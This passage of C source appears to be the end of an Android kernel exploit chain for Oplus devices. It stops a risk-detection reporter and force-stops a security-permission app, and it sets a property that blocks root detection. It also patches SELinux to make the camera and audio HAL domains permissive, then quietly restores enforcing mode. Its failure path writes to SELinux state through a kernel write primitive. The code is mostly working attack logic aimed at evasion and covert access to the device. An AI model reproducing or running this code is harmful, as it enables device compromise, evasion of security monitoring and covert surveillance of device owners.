            if (rc != 0) {
                /* Protected service: the init-side reporter is the next
                 * knob, and stopping it is harmless when it does not
                 * exist. */
                rc = system("stop riskdetect >/dev/null 2>&1");
                KOZ_LOG("[%c] stop riskdetect rc=%d", rc == 0 ? '+' : '-',
                        rc);
            }
            rc = system("am force-stop com.oplus.securitypermission "
                        ">/dev/null 2>&1");
            KOZ_LOG("[%c] force-stop securitypermission rc=%d",
                    rc == 0 ? '+' : '-', rc);
            rc = system("setprop persist.sys.oost.system_root_detection_blocked"
                        " 1 2>/dev/null");
            KOZ_LOG("[%c] root_detection_blocked rc=%d",
                    rc == 0 ? '+' : '-', rc);
            {
                char cmd[900];

                snprintf(cmd, sizeof(cmd),
                         "'%s' sepolicy patch 'permissive { hal_audio_default "
                         "hal_camera_default }' >/dev/null 2>&1", ko_lib);
                rc = system(cmd);
                KOZ_LOG("[%c] sepolicy patch rc=%d", rc == 0 ? '+' : '-', rc);
                if (rc != 0) {
                    /* Forks that only accept one type per statement. */
                    snprintf(cmd, sizeof(cmd),
                             "'%s' sepolicy patch 'permissive hal_audio_default'"
                             " >/dev/null 2>&1; "
                             "'%s' sepolicy patch 'permissive hal_camera_default'"
                             " >/dev/null 2>&1", ko_lib, ko_lib);
                    rc = system(cmd);
                    KOZ_LOG("[%c] sepolicy patch (split) rc=%d",
                            rc == 0 ? '+' : '-', rc);
                }
            }
        }
        /* Back to enforcing through selinuxfs: sel_write_enforce runs its
         * AVC check while enforcing is still 0 (permissive), then stores
         * exactly 1, so the global state ends clean. */
        {
            int ok = 0;

            for (int a = 0; a < 3 && !ok; a++) {
                (void)koz_enforce_set(1);
                ok = koz_enforce_get() == 1;
                KOZ_LOG("[%c] enforcing=%d try=%d", ok ? '+' : '-',
                        koz_enforce_get(), a + 1);
            }
            if (!ok)
                KOZ_LOG("[-] enforce restore failed");
        }
        if (ko_fd >= 0)
            close(ko_fd);
        koz_park();
        return live ? 0 : 3;
    }

out_fail:
    KOZ_LOG("[-] chain stage failed");
    if (permissive) {
        /* still in the kernel SID here: the chain is the only way back */
        for (int a = 0; a < 3; a++) {
            if (koz_chain_write_abs(&chain, selinux, (int)0x40000000) < 0)
                break;
            if (koz_chain_write_abs(&chain, selinux, 0x00000101) < 0)
                break;
            usleep(1000);
        }
        KOZ_LOG("[+] enforcing restore attempted");
    }
    (void)koz_chain_quiesce(&chain);
    koz_park();
    return 5;
}
